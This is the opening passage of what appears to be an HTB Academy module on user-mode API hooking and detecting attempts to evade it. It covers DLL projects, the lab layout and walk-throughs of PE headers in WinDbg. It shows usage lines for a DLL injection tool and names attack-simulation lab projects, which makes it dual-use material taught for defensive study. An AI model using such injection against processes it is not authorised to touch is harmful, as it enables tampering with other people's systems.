<!-- htb-academy-module: 311 -->

# Introduction

---

To gain insight into system behavior, a security solution can rely on a broad set of `telemetry sources` and `observability tools` that capture a wide spectrum of activities. This includes not only the internal operations of processes but also user behavior, inter-process interactions, system calls, and kernel-level events. These data points span various levels of abstraction, offering comprehensive coverage of how the system is used and potentially misused.

The interfaces, technologies, and tools listed below enable real-time collection of such data and form the foundation for building detection rules and logic tailored to identifying `Techniques, Tactics, and Procedures (TTPs)`.

| Technology/Technique                   | Description                                                                 |
|-----------------------------|-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| `Windows Management Instrumentation (WMI)` | High-level query interface for accessing real-time system information (e.g., running processes, installed software, network configuration). Widely used by administrators and monitoring and security tools, but also by attackers for reconnaissance.                                      |
| `Sysmon`                      | Advanced telemetry tool from Sysinternals. Captures low-level system activity (process creation, image loading, registry changes, network connections, WMI activity, pipe access, named objects, etc.) and logs it to the Event Log via Event Tracing for Windows (ETW). Configurable via XML to filter or enrich events. Supports parent-child tracking and hashes. |
| `Windows Event Logs`          | Centralized logging system (Application, Security, System). Captures standard OS and application events like logons, service changes, driver loading, policy changes, and errors. Accessible via Event Viewer or APIs.                                                                |
| `User-Mode API Hooking`       | Intercepts user-mode APIs like `CreateProcess`, `VirtualAlloc`, and `WriteProcessMemory` by injecting custom DLLs, patching the Import Address Table (IAT), or applying inline hooks. Often used by debuggers, malware, and security products for redirection or behavior tracking.        |
| `ETW (Event Tracing for Windows)` | High-performance logging framework built into Windows. Used by the kernel, system services, applications, and tools like Sysmon to emit telemetry. Supports real-time and file-based tracing. Can be consumed by tools like WPR, xperf, logman, or EDR agents. Acts as the `backbone` of many modern telemetry sources. |
| `Kernel-Mode ETW Providers`  | Kernel providers emit events (e.g., process/thread/image load, memory, network, Threat-Intelligence). Supports real-time and recorded tracing.                                                                                                                                     |
| `Security Auditing / Audit Policy` | When enabled, logs sensitive actions (e.g., logons, object access, policy changes) into the Security log.                                                                                                                                                                        |
| `Hypervisor-Based Monitoring` | Uses virtualization extensions (Intel VT-x, AMD-V) to monitor kernel-level events from outside the guest OS. Employed by advanced EDRs or sandbox platforms.                                                                                                                        |
| `MiniFilter Drivers`          | File system filter drivers intercept file I/O operations. Used in EDRs, AVs, Data Leak Prevention (DLP) tools, and ransomware protection solutions.                                                                                                                               |
| `Kernel Callbacks`            | This type of callback allow drivers or the operating system to be notified when certain system-level events occur, such as process creation, thread creation, image loading, registry access, or object handle operations. Its purpose is to let kernel-mode components (like antivirus or monitoring drivers) observe or intercept these events in real time without needing to constantly poll the system. |

Throughout this module, we will focus on user-mode API hooking and the detection techniques associated with it, including kernel return instrumentation. We will explore the complete set of documented and undocumented methods offered by Windows and the Win32 API to intercept and instrument function calls. These mechanisms will be used to assess how observable and detectable such activities are from a defensive standpoint.

API interception is largely considered the most powerful form of telemetry collection as it provides the deepest insights into how applications interact with the operating system. It has also historically been the most common user-mode telemetry approach used by endpoint security solutions such as EDRs. By hooking into critical user-mode functions, a security product can monitor sensitive operations in real time, such as memory allocation, process creation, file access, and network communication.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <a href="https://academy.hackthebox.com/course/preview/windows-kernel-telemetry--detection-techniques">Windows Kernel Telemetry & Detection Techniques</a> module on HTB Academy focuses on implementing detection mechanisms from a kernel-level perspective. It notably explores kernel callbacks, filtering drivers, kernel-mode ETW providers, and kernel-level system call hooking.</p>
    </div>
</div>

However, monitoring API hooking from user mode comes with inherent limitations. By design, the user-mode abstraction level `cannot be fully trusted`, making it vulnerable to various evasion techniques. As we progress through this module, we will examine the various strategies attackers use to evade function call interception mechanisms deployed for defensive purposes. We will then explore how to implement defensive measures (artifacts) to identify and respond to these evasion attempts.

--- 
## Dynamic-Link Libraries (DLLs)

[Dynamic-link libraries (DLLs)](https://en.wikipedia.org/wiki/Dynamic-link_library) are modules that contain functions and data used by multiple applications simultaneously, promoting modularity and efficient memory usage. Unlike static libraries (`.lib` files), which are linked into an application's executable at compile time, DLLs are loaded at runtime, allowing for shared code among programs and smaller executable sizes.

Modifying a process's executable code to change its behavior is often very difficult or even impossible in some cases. Therefore, to alter a program's behavior at runtime for defensive purposes, such as redirecting certain function calls to our own analysis functions, we create DLLs that will be injected into the target process. Since DLLs are mapped into the process's virtual memory space, once injected, they have access to the entire `virtual memory space` of that process. This allows them to control that memory space by modifying protections on certain regions using functions like [VirtualProtectEx](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotectex) without requiring special privileges.

Defensive DLLs are typically injected using a method called [Kernel APC (Asynchronous Procedure Call) injection](https://wikileaks.org/ciav7p1/cms/page_7995523.html), which leverages kernel-mode drivers. This technique allows the driver to queue a special [APC](https://learn.microsoft.com/en-us/windows/win32/sync/asynchronous-procedure-calls) to a targeted user-mode thread, causing the DLL to be loaded stealthily within the context of that thread. Kernel APC injection is favored in defensive scenarios because `it operates at a very low level` in the system, making it harder for malicious software to detect or block the injection process.

Here, we will simulate DLL injection on process creation/runtime using `InjectDll.exe`. All the detection techniques we implement will be contained within the DLLs that we inject through `InjectDll.exe`:

```shell
C:\>InjectDll.exe
Usage:
  /run /pid <PID> /dllpath <DLL>
  /create /path <EXE_PATH> /dllpath <DLL>
  [Optional] /yara
```

In the following example, `InjectDll.exe` is used to inject the `ToInject.dll` DLL into the running process with PID `7493`:

```shell
C:\>InjectDll.exe /run /pid 7493 /dllpath C:\Path\To\Dll\ToInject.dll 
```

`InjectDll.exe` is used to create a process named `Artifact.exe` and inject the `ToInject.dll` into it. Note the use of the `/yara` flag, which instructs `InjectDll.exe` to first inject the dependencies required by the [YARA library in order to enable the usage of its features](https://yara.readthedocs.io/en/stable/capi.html).

```shell
C:\>InjectDll.exe /create /pid C:\Patg\To\Artifact.exe /dllpath C:\Path\To\Dll\ToInject.dll /yara
```

At certain points, we will use the YARA interface to search for patterns within the buffers processed by the functions we intercept.

---

#### Creating a Dynamic Link Library in Visual Studio

We will use `Visual Studio` as the IDE throughout this module. Each Visual Studio project corresponds to a DLL or another executable. A Visual Studio solution contains multiple projects.

To create a Dynamic-Link Library project in Visual Studio, select "`Create a new project`" and search for "`Dynamic-Link Library (DLL)`".

![Visual Studio 2022 start screen with options: Clone a repository, Open a project or solution, Open a local folder, and Create a new project. Recent projects listed on the left.](images/module-311-005.png)

![Create a new project screen in Visual Studio with recent project templates. Dynamic-Link Library (DLL) option highlighted.](images/module-311-004.png)

Once the DLL is created, Visual Studio will generate the following project structure. 

![Solution Explorer in Visual Studio showing project "Dll1" with folders: References, Header Files, Resource Files, and Source Files.](images/module-311-003.png)

In reality, the four generated files are not placed in any folder; they are simply represented that way visually. 

We can choose to organize our source files by placing them in a folder named `src`. To do this, select the "`Show All Files`" icon.

![Solution Explorer in Visual Studio showing project "Dll1" with folders: References, Header Files, Resource Files, and Source Files. Sync icon highlighted.](images/module-311-002.png)

Then, right-click on the project, select "`Add`", choose "`New Folder`", name it `src`, and drag all the files into this new `src` folder:

![Solution Explorer in Visual Studio showing project "Dll1" with "src" folder containing files: dllmain.cpp, framework.h, pch.cpp, and pch.h.](images/module-311-001.png)

You can also create a new project within an existing solution or from an empty one by right-clicking on the solution name and selecting `Add` → `New Project`.


#### Attach Reasons

The file `dllmain.cpp` serves as the DLL's entry point. This entry point typically handles four types of attachment reasons:

```cpp
// dllmain.cpp : Defines the entry point for the DLL application.
#include "pch.h"

BOOL APIENTRY DllMain( HMODULE hModule,
                       DWORD  ul_reason_for_call,
                       LPVOID lpReserved
                     )
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

The table below explains the purpose of each of these attachment reasons.

| Reason               | Description                                                                                                                                                                                                                                  |                        |
| -------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------- |
| `DLL_PROCESS_ATTACH` | The DLL is being loaded into the virtual address space of the current process, either during process startup or via a call to `LoadLibrary`. This is an opportunity to initialize any instance data or allocate resources needed by the DLL. |                        |
| `DLL_THREAD_ATTACH`  | A new thread is being created in the current process. The system calls the DLL's entry point function so that the DLL can allocate resources for the new thread, such as thread-local storage (TLS).                                         |                        |
| `DLL_THREAD_DETACH`  | A thread is exiting cleanly. The DLL can use this notification to free resources allocated for the thread, such as TLS data.                                                                                                                    |                        |
| `DLL_PROCESS_DETACH` | The DLL is being unloaded from the virtual address space of the calling process, either due to process termination or a call to `FreeLibrary`. The DLL should use this opportunity to clean up all resources allocated for the process.      | |

#### DLL Compilation 

To compile a DLL or any project meant to generate an executable, simply right-click on the project and select "`Build`".

![Solution Explorer in Visual Studio showing "Defensive-Artifacts" solution with 17 projects. Context menu open for "DefensiveDll" with options like Build, Rebuild, and Clean.](images/module-311-008.png)

After successful compilation, the Visual Studio output console displays the path where the compiled DLL has been generated:

![Visual Studio Output window showing build process. Build succeeded for "test.vcxproj" with output path highlighted: C:\Low-Level-Detectability\Defensive-Artifacts\x64\Release\test.dll.](images/module-311-007.png)

#### Precompiled Headers

In Visual Studio DLL projects, precompiled headers are enabled by default to improve build efficiency by preventing repeated compilation of the same headers across different source files. The file `pch.h` serves as the designated header that must be included in our source files to utilize these precompiled headers. If we omit including `pch.h`, the compiler will generate an error of type "`unexpected end of file while looking for precompiled header`". To prevent this, we can disable precompiled headers in our project settings, which removes the requirement to include `pch.h` in our source files.

![Property Pages for "ManualSyscallMonitor" in Visual Studio. Configuration set to Active(Release), Platform to Active(x64). "Precompiled Headers" section shows "Not Using Precompiled Headers" highlighted.](images/module-311-006.png)

Afterward, you can delete the files generated by Visual Studio and keep only `dllmain.cpp`.

---
## Module's Lab

A Windows 10 22H2 machine is provided with this module. It includes all the tools and artifacts used throughout the module, organized in the folder `C:\Low-Level-Detectability`.

```text
📁 C:\Low-Level-Detectability\
	📁 Defensive-Artifacts (Visual Studio Solution)
		📁 DefensiveDll
			📁 src
		📁 IndirectSyscallMonitor
			📁 src	
	📁 Malicious-Artifacts (Visual Studio Solution)
		📁 ApcQueueInject
			📁 src
		📁 CommandLineSpoof
			📁 src
	📁 Compiled
	📁 Dependencies
	📁 Challenges
	📁 Skills-Assessment
```

* `Defensive-Artifacts`: Visual Studio solution containing all the defensive DLL projects.
* `Malicious-Artifacts`: Visual Studio solution with artifacts used to test detection techniques.
* `Compiled`: Contains the compiled `.exe` and `.dll` files from all the projects in the two solutions mentioned above.
* `Challenges`: Contains the executables to use in the various challenges/exercises.
* `Skills-Assessment`: Contains the artifact to use in the final Skills Assessment.

---
## Microsoft Documentation

The Microsoft documentation on the Win32 API will be our best ally throughout this module. Do not hesitate to look up the definition or purpose of any Win32 API function we use or any related structure.

![Documentation page for the "VirtualAlloc" function in "memoryapi.h". Describes reserving or changing memory state in virtual address space. Includes syntax section with C++ code snippet. Sidebar lists related functions.](images/module-311-009.png)

---
## Undocumented Structures/Functions Resources

We will also use undocumented functions and structures throughout this module. Several notable resources provide detailed information on these undocumented elements:

* The [Vergilius Project](https://www.vergiliusproject.com/): an online resource that offers a comprehensive collection of Microsoft Windows kernel structures, unions, and enumerations, many of which are undocumented and not found in the Windows Driver Kit (WDK) headers.
* [NtDoc](https://ntdoc.m417z.com/): A community-driven collection of information about Native API functions and internal NT structures, often extracted from reverse engineering efforts and symbol analysis.
* [Geoff Chappell’s Windows Documentation](https://www.geoffchappell.com/studies/windows/index.htm): An in-depth exploration of undocumented Windows behavior and internal APIs, compiled from years of research.
* [ReactOS Source Code](https://github.com/reactos/reactos): An open-source Windows-compatible operating system whose source code offers valuable insights into undocumented behavior and implementation details of Windows internals.
* `Windows symbol files (PDBs)`: While not a standalone resource, loading symbol files with tools like WinDbg can reveal internal structure layouts and function names, even for undocumented components.

---

## WinDbg 

[WinDbg](https://en.wikipedia.org/wiki/WinDbg) is a powerful Windows debugger used for analyzing and troubleshooting both user-mode and kernel-mode software. We will use WinDbg as the main debugger for the basic debugging tasks we will perform on the kernel, processes, and threads. WinDbg is included in the lab provided with this module.

#### Debugging a running process
To debug a running process, open the `File` menu, select "`Attach to Process`", and enter either the process ID or its name in the search bar to locate and attach to it.


#### Starting a process from WinDbg
To start debugging a process from WinDbg, go to `File`, then `Start debugging`, select `Attach to process`, choose `Launch executable` or `Launch executable (advanced)`, and then locate the process we want to debug.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The HTB Academy module <a href="https://academy.hackthebox.com/course/preview/introduction-to-dynamic-analysis-with-windbg">Introduction to Dynamic Analysis with WinDbg</a> provides a complete overview of how to use WinDbg in both user mode and kernel mode for detecting malware and rootkits behavior.</p>
    </div>
</div>


# Windows Portable Executable (PE) Format

---

Let's take a brief look at the Portable Executable (PE) format and highlight some concepts that will be important later on. The PE format is the standard file format used by Windows for executables, dynamic-link libraries, device drivers, and other binary files. It defines how executable `code`, `data`, `resources`, and `metadata` are organized within a file, following a `well-defined` structure. This structure includes headers, section tables, import and export directories, and other essential data used by the Windows loader. A solid understanding of the PE format is essential for analyzing the internal behavior of Windows executables. Given its richness and depth, we will concentrate on the most `relevant aspects` of the PE format that will be important for the rest of this module.


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **PE-bear**: `C:\Low-Level-Detectability\Tools\PE-bear\PE-bear.exe`

---

Win32 APIs such as [CreateProcessA](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessa) or [CreateProcessAsUserA](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessasusera) allow the creation of a new process. Each process is created from an image that contains all the data related to how the process should be initialized. The component responsible for process creation in Windows is the `Windows loader`, which interprets this data and handles the creation of the process. On Linux, a process image follows the `Executable and Linkable Format (ELF)`, while on Windows, a process image follows the `Portable Executable (PE) format`.

---

#### Portable Executable (PE) File Components

A Portable Executable image is composed of four elements:

* `DOS Header`: This initial 64-byte structure (`IMAGE_DOS_HEADER`) begins with the magic number `0x5A4D` (`MZ`) and includes the `e_lfanew` field at offset `0x3C`, which points to the start of the PE header. Although obsolete in modern Windows systems, it remains essential for validating the executable and locating the NT headers.

* `DOS Stub`: Located immediately after the DOS header, this is a minimal MS-DOS program that displays "This program cannot be run in DOS mode" when executed in a DOS environment. While it serves no purpose in modern Windows execution, it ensures legacy compatibility.

* `PE Header` (or `NT Header`): Found at the offset specified by `e_lfanew`, this header begins with the 4-byte ASCII signature `PE` (`0x5045`), marking the beginning of the NT headers and confirming the PE format. It consists of two main substructures: the `File Header` and the `Optional Header`.

  * `File Header` (`COFF File Header)`: This 20-byte IMAGE\_FILE\_HEADER contains essential metadata such as the target machine architecture, the number of sections, the timestamp, the size of the optional header, and flags indicating file type (e.g., executable or DLL).
  * `Optional Header` (`IMAGE_OPTIONAL_HEADER`): Despite the name, this header is mandatory and contains crucial runtime information, including the magic value (PE32 or PE32+), `AddressOfEntryPoint`, `ImageBase`, section alignment values, stack and heap sizes, and the `DataDirectory` array, which holds pointers to key structures like the import and export tables, relocations, and resources.

* `Section Table`: Following the Optional Header, this table consists of `IMAGE_SECTION_HEADER` entries, one for each section. Each entry describes the section name (`.text`, `.data`, `.rdata`, `.rsrc`, etc.), its size on disk and in memory, relative virtual address (RVA), and access permissions. The loader uses this information to correctly map each section into memory.

The following diagram shows the structure of a PE file and the location of each element within this structure. We will later explore in more detail how to parse the different elements of the PE image of a running process.

![Diagram of a Portable Executable (PE) file structure. Includes DOS Header, DOS Stub, PE Header, File Header, Optional Header with Data Directory, and Section Table. Arrows point to Export, Import, Resource, and Exception Tables, and sections like .text and .data.](images/module-311-011.svg)

When a PE-format executable or DLL is launched, the `Windows loader` (via APIs like `CreateProcess` and internal routines in `ntdll.dll`/`kernel32.dll`) reads the DOS header to locate the NT header, then parses the COFF and Optional headers to determine the architecture, entry point, image base, and section layout. It allocates virtual memory, maps each section at its RVAs with proper access protections, applies relocations if the preferred base address is unavailable, loads required DLLs, resolves function addresses by populating the Import Address Table, and finally transfers control to the entry point to begin execution, all orchestrating the conversion from static file to running Windows process.

Unlike dynamic analysis, a PE format image can be parsed statically using a tool like [PE-bear](https://github.com/hasherezade/pe-bear).

---

#### Parsing PE Image Components at Runtime

Let us take a look at how we can parse and interpret some of the previously discussed structures in a running process, that is, after the PE loader has loaded the process into memory and executed it. Start by launching a `powershell.exe` process and attaching WinDbg to it (`File` -> `Start Debugging` -> `Attach to process` -> search for `powershell`):

![WinDbg interface showing "Start debugging" screen. Options include "Launch executable" and "Attach to process." The process list is filtered for "powershell.exe," with one instance selected.](images/module-311-010.png)

The [lm](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/lm--list-loaded-modules-) ("List Loaded Modules") command in WinDbg displays all modules currently loaded in memory for a given process. The "`m`" parameter allows us to target a specific module. Here, we want to display only the start and end addresses of the PowerShell's in-memory PE image. Here, `powershell.exe` image starts at address `00007ffdde6b0000`:

```shell
0:001> lmmpowershell
Browse full module list
start             end                 module name
00007ffd`de6b0000 00007ffd`de72c000   powershell   (pdb symbols)          C:\ProgramData\Dbg\sym\powershell.pdb\CA5ECA99081720C42AB9AF3DC0121D4D1\powershell.pdb
```

Using the [dt](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/dt--display-type-) command, we can parse the beginning of the PE image header in memory, specifically its DOS header, which is defined by the `IMAGE_DOS_HEADER` structure:

```shell
0:001> dt ntdll!_IMAGE_DOS_HEADER 00007ffd`de6b0000
   +0x000 e_magic          : 0x5a4d
   +0x002 e_cblp           : 0x90
   +0x004 e_cp             : 3
   +0x006 e_crlc           : 0
   +0x008 e_cparhdr        : 4
   +0x00a e_minalloc       : 0
   +0x00c e_maxalloc       : 0xffff
   +0x00e e_ss             : 0
   +0x010 e_sp             : 0xb8
   +0x012 e_csum           : 0
   +0x014 e_ip             : 0
   +0x016 e_cs             : 0
   +0x018 e_lfarlc         : 0x40
   +0x01a e_ovno           : 0
   +0x01c e_res            : [4] 0
   +0x024 e_oemid          : 0
   +0x026 e_oeminfo        : 0
   +0x028 e_res2           : [10] 0
   +0x03c e_lfanew         : 0n240
```

`e_lfanew` is a relative virtual address (RVA) to the PE/NT header of the image. By adding its value (240 in decimal here) to the image base address, we obtain the NT header, which we can interpret as an `_IMAGE_NT_HEADERS64` structure.

```shell
0:001> dt ntdll!_IMAGE_NT_HEADERS64 00007ffd`de6b0000+0n240
   +0x000 Signature        : 0x4550
   +0x004 FileHeader       : _IMAGE_FILE_HEADER
   +0x018 OptionalHeader   : _IMAGE_OPTIONAL_HEADER64
```

The file header can be accessed by adding its offset within the structure (`0x04`) to the address of the PE/NT header, as the file header is nested inside the PE/NT header.

Here, the file header shows the machine type (`0x8664` means 64-bit architecture), the number of sections the file has (`6`), a timestamp indicating when the file was created, pointers related to debugging symbols (both zero here, meaning no symbol table), the size of an optional header that contains more detailed information, and flags (characteristics) that describe the file's properties, such as whether it's an executable or a DLL.

```shell
0:001> dt _IMAGE_FILE_HEADER 00007ffd`de6b0000+0n240+0x4
combase!_IMAGE_FILE_HEADER
   +0x000 Machine          : 0x8664
   +0x002 NumberOfSections : 6
   +0x004 TimeDateStamp    : 0xcb0b8e31
   +0x008 PointerToSymbolTable : 0
   +0x00c NumberOfSymbols  : 0
   +0x010 SizeOfOptionalHeader : 0xf0
   +0x012 Characteristics  : 0x22
```

The optional header can also be accessed by adding its offset, `0x18`, within the PE header. 

```shell
0:001> dt _IMAGE_OPTIONAL_HEADER64 00007ffd`de6b0000+0n240+0x18
combase!_IMAGE_OPTIONAL_HEADER64
   +0x000 Magic            : 0x20b
   +0x002 MajorLinkerVersion : 0xe ''
   +0x003 MinorLinkerVersion : 0x14 ''
   +0x004 SizeOfCode       : 0x10a00
   +0x008 SizeOfInitializedData : 0x68000
   +0x00c SizeOfUninitializedData : 0
   +0x010 AddressOfEntryPoint : 0x4450
   +0x014 BaseOfCode       : 0x1000
   +0x018 ImageBase        : 00007ffd`de6b0000
   +0x020 SectionAlignment : 0x1000
   +0x024 FileAlignment    : 0x200
   +0x028 MajorOperatingSystemVersion : 0xa
   +0x02a MinorOperatingSystemVersion : 0
   +0x02c MajorImageVersion : 0xa
   +0x02e MinorImageVersion : 0
   +0x030 MajorSubsystemVersion : 0xa
   +0x032 MinorSubsystemVersion : 0
   +0x034 Win32VersionValue : 0
   +0x038 SizeOfImage      : 0x7c000
   +0x03c SizeOfHeaders    : 0x400
   +0x040 CheckSum         : 0x82b73
   +0x044 Subsystem        : 3
   +0x046 DllCharacteristics : 0xc160
   +0x048 SizeOfStackReserve : 0x80000
   +0x050 SizeOfStackCommit : 0x2000
   +0x058 SizeOfHeapReserve : 0x100000
   +0x060 SizeOfHeapCommit : 0x1000
   +0x068 LoaderFlags      : 0
   +0x06c NumberOfRvaAndSizes : 0x10
   +0x070 DataDirectory    : [16] _IMAGE_DATA_DIRECTORY
```

This structure, of type  `IMAGE_OPTIONAL_HEADER64`, provides the following details:

* `Magic (0x20B)`: Identifies the file as a 64-bit PE32+ format.

* `AddressOfEntryPoint (0x4450)`: Specifies the Relative Virtual Address (RVA) to the entry point function, relative to the image base, where execution begins. This is the RVA to the program's main function, which serves as the entry point to the executable code contained in the `.text` section.

* `ImageBase (0x00007ffdde6b0000)`: Indicates the preferred load address of the image in memory.

* `SectionAlignment (0x1000)`: Defines the alignment of sections when loaded into memory, in bytes. Here, the section alignment is 4 KB (4096 bytes). 

* `FileAlignment (0x200)`: Specifies the alignment of the raw data of sections in the image file, in bytes. `0x200` means a file alignment of 512 bytes, so raw data of sections in the file is aligned on 512-byte boundaries.

* `SizeOfImage (0x7C000)`: Denotes the size of the image, including all headers, in bytes. 

* `SizeOfHeaders (0x400)`: Indicates the combined size of the MS-DOS header, PE headers, and section table, in bytes.

* `CheckSum (0x82B73)`: Provides the image file checksum, used for file integrity verification. 

* `Subsystem (3)`: Specifies the required subsystem for the image; a value of 3 indicates a Windows Console (CUI) application.

* [`DllCharacteristics`](https://microsoft.github.io/AttackSurfaceAnalyzer/v2.2/api/AttackSurfaceAnalyzer.Types.DLLCHARACTERISTICS.html) `(0xC160)`: Defines the characteristics of the DLL, such as whether it supports a dynamic base and [NX](https://learn.microsoft.com/en-us/windows/win32/win7appqual/dep-nx-protection) compatibility.

---

#### Data Directories

The optional header also includes several entries of type `IMAGE_DATA_DIRECTORY` grouped in the `DataDirectory` array. Each of these entries can be displayed using the [dx](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/dx--display-visualizer-variables-) command by accessing the `DataDirectory` offset from the optional header:

```shell
0:001> dx -r1 (*((combase!_IMAGE_DATA_DIRECTORY (*)[16])0x00007ffd`de6b0000+0n240+0x18+0x70))

    [0]              [Type: _IMAGE_DATA_DIRECTORY]
    [1]              [Type: _IMAGE_DATA_DIRECTORY]
    [2]              [Type: _IMAGE_DATA_DIRECTORY]
    [3]              [Type: _IMAGE_DATA_DIRECTORY]
    [4]              [Type: _IMAGE_DATA_DIRECTORY]
    [5]              [Type: _IMAGE_DATA_DIRECTORY]
    [6]              [Type: _IMAGE_DATA_DIRECTORY]
    [7]              [Type: _IMAGE_DATA_DIRECTORY]
    [8]              [Type: _IMAGE_DATA_DIRECTORY]
    [9]              [Type: _IMAGE_DATA_DIRECTORY]
    [10]             [Type: _IMAGE_DATA_DIRECTORY]
    [11]             [Type: _IMAGE_DATA_DIRECTORY]
    [12]             [Type: _IMAGE_DATA_DIRECTORY]
    [13]             [Type: _IMAGE_DATA_DIRECTORY]
    [14]             [Type: _IMAGE_DATA_DIRECTORY]
    [15]             [Type: _IMAGE_DATA_DIRECTORY]
```
[Data directories](
https://learn.microsoft.com/en-us/windows/win32/debug/pe-format#optional-header-data-directories-image-only) are like a table of contents that point to special sections inside the PE file. Here are the different data directories included in a PE image, along with their associated structures:

| Index | Name                       | Description                                       | Associated structure              |
| ----- | -------------------------- | ------------------------------------------------- | ------------------------------- |
| 0     | Export Table               | Addresses and sizes of exported functions/data.   | `IMAGE_EXPORT_DIRECTORY`        |
| 1     | Import Table               | Information about imported functions and DLLs.    | `IMAGE_IMPORT_DESCRIPTOR`       |
| 2     | Resource Table             | Embedded resources like icons, dialogs, etc.      | `IMAGE_RESOURCE_DIRECTORY`      |
| 3     | Exception Table            | Exception handling data (e.g., for SEH).          | `IMAGE_RUNTIME_FUNCTION_ENTRY`  |
| 4     | Certificate Table          | Digital signature information (Authenticode).     | `WIN_CERTIFICATE`               |
| 5     | Base Relocation Table      | Addresses for relocation if image base changes.   | `IMAGE_BASE_RELOCATION`         |
| 6     | Debug Directory            | Debugging information (e.g., symbols, PDB paths). | `IMAGE_DEBUG_DIRECTORY`         |
| 7     | Architecture               | Reserved.                                          | —                               |
| 8     | Global Ptr                 | Reserved.                                          | —                               |
| 9     | TLS Table                  | Thread Local Storage data.                        | `IMAGE_TLS_DIRECTORY`           |
| 10    | Load Config Table          | Security configurations (e.g., CFG, SEH).         | `IMAGE_LOAD_CONFIG_DIRECTORY`   |
| 11    | Bound Import               | Pre-bound import information for optimization.    | `IMAGE_BOUND_IMPORT_DESCRIPTOR` |
| 12    | Import Address Table (IAT) | Runtime addresses of imported functions.          | `IMAGE_THUNK_DATA`              |
| 13    | Delay Import Descriptor    | Information on delay-loaded imports.              | `IMAGE_DELAYLOAD_DESCRIPTOR`    |
| 14    | CLR Runtime Header         | .NET metadata and runtime information.            | `IMAGE_COR20_HEADER`            |
| 15    | Reserved                   | Reserved; must be zero.                           | —                               |

Let us take a closer look at some of the data directories of the `kernelbase.dll` module, loaded by `powershell.exe`, which provides the process with interfaces to interact with the Win32 API.

First, we locate its base address using the `lm` command. Here, the `kernelbase.dll` module starts at address `00007ffdde6b0000`. We also retrieve the value of `e_lfanew`.

```shell
0:020> lm m kernelbase
Browse full module list
start             end                 module name
00007ffd`de6b0000 00007ffd`de9a6000   KERNELBASE   (pdb symbols) 

0:020> dt _IMAGE_DOS_HEADER 00007ffd`de6b0000 e_lfanew
combase!_IMAGE_DOS_HEADER
   +0x03c e_lfanew : 0n256
```

Our goal is to analyze the data directories that describe the functions imported by `kernelbase.dll` from other modules and the functions it exports for use by the modules that load it. The data directory at offset `0` describes a module's exports, while the directory at offset `1` describes the imports.

```shell
0:020> dt _IMAGE_NT_HEADERS64 00007ffd`de6b0000+0n256 OptionalHeader.DataDirectory[0].VirtualAddress
combase!_IMAGE_NT_HEADERS64
   +0x018 OptionalHeader                                 : 
      +0x070 DataDirectory                                  : [0] 
         +0x000 VirtualAddress                                 : 0x2a0ec0
		 
0:020> dt ntdll!_IMAGE_NT_HEADERS64 00007ffd`de6b0000+0n256 OptionalHeader.DataDirectory[1].VirtualAddress
   +0x018 OptionalHeader                                 : 
      +0x070 DataDirectory                                  : [1] 
         +0x000 VirtualAddress                                 : 0x2afe0c
```

Each of these entries provides the relative virtual address (RVA) of the section that describes the data it contains.

---

#### Export Address Table (EAT)

The virtual address of the export directory of `kernelbase.dll` is `0x2a0ec0`. By adding this address to the module's base address, we can access the data of the structure, which is of type `IMAGE_EXPORT_DIRECTORY`:

```shell
0:020> dt _IMAGE_EXPORT_DIRECTORY 00007ffd`de6b0000+0x2a0ec0
combase!_IMAGE_EXPORT_DIRECTORY
   +0x000 Characteristics  : 0
   +0x004 TimeDateStamp    : 0xa1c3e870
   +0x008 MajorVersion     : 0
   +0x00a MinorVersion     : 0
   +0x00c Name             : 0x2a5984
   +0x010 Base             : 1
   +0x014 NumberOfFunctions : 0x776
   +0x018 NumberOfNames    : 0x776
   +0x01c AddressOfFunctions : 0x2a0ee8
   +0x020 AddressOfNames   : 0x2a2cc0
   +0x024 AddressOfNameOrdinals : 0x2a4a98
```

The structure includes, among other members, `AddressOfFunctions`, which is an array of 32-bit values (DWORD). Each entry is an RVA that points to the start of an exported function in `kernelbase.dll`.

```shell
0:020> dd 00007ffd`de6b0000+0x2a0ee8
00007ffd`de950ee8  00108970 0006da80 00071ac0 0006d9d0
00007ffd`de950ef8  00120bd0 00120d10 00120dd0 00120f70
00007ffd`de950f08  002a5a93 002a5ac9 0008da40 00079620
00007ffd`de950f18  0007b390 0007c010 00121100 000953c0
00007ffd`de950f28  00121170 001211d0 00075bf0 00121240
00007ffd`de950f38  00121280 001212f0 0011dc90 0011de10
00007ffd`de950f48  0010ab10 00095470 0008a910 000872d0
00007ffd`de950f58  0008c9e0 0007ee80 00121380 000838b0
```

Disassembling a few exported function RVAs converted to absolute addresses reveals their symbols and starting instructions:

```shell
0:020> u 00007ffd`de6b0000+00108970 L1
KERNELBASE!ARI::Internal::PackageSidFromProductId:
00007ffd`de7b8970 488bc4          mov     rax,rsp

0:020> u 00007ffd`de6b0000+0006da80 L1
KERNELBASE!AccessCheck:
00007ffd`de71da80 4c8bdc          mov     r11,rsp

0:020> u 00007ffd`de6b0000+00071ac0 L1
KERNELBASE!AccessCheckAndAuditAlarmW:
00007ffd`de721ac0 488bc4          mov     rax,rsp
```
 
`AddressOfNames` contains the names of exported functions in alphabetical order. It can also be accessed by converting its RVA to an absolute address. Each entry in the table corresponds to an exported function name:

```shell
0:020> da 00007ffd`de6b0000+002a59ab
00007ffd`de9559ab  "AccessCheck"

0:020> da 00007ffd`de6b0000+002a59b7
00007ffd`de9559b7  "AccessCheckAndAuditAlarmW"

0:020> da 00007ffd`de6b0000+002a59d1
